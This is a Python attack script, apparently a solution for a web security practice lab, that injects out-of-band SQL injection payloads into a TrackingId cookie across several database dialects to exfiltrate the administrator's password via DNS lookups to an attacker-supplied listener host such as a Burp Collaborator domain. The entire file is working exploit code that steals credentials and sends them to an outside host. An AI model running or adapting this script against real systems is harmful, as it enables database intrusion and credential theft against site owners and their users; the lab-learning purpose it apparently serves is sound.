#!/usr/bin/env python3
from urllib.parse import quote

from lib.client import Target, base_parser
from lib.sqli import dialects

EXPR = "SELECT password FROM users WHERE username='administrator'"


def main() -> None:
    ap = base_parser()
    ap.add_argument("listener", help="OOB listener hostname (e.g. Burp Collaborator domain)")
    args = ap.parse_args()

    with Target.from_url(args.url, session=args.session, http2=False) as target:
        tracking = target.grab_cookie("TrackingId") or "x"
        fired = []
        for dialect in dialects.CANDIDATES:
            suffix = dialect.oob_exfil(args.listener, EXPR)
            if suffix is None:
                continue
            payload = quote(f"{tracking}' {suffix}", safe="")
            target.get("/", inject={"TrackingId": payload})
            fired.append(dialect.name)

    print("fired OOB exfil payload for:", ", ".join(fired) or "(none)")
    print(f"the admin password is the subdomain prefixed to {args.listener}")
    print("in the DNS interaction (e.g. <PASSWORD>." + args.listener + ")")


if __name__ == "__main__":
    main()
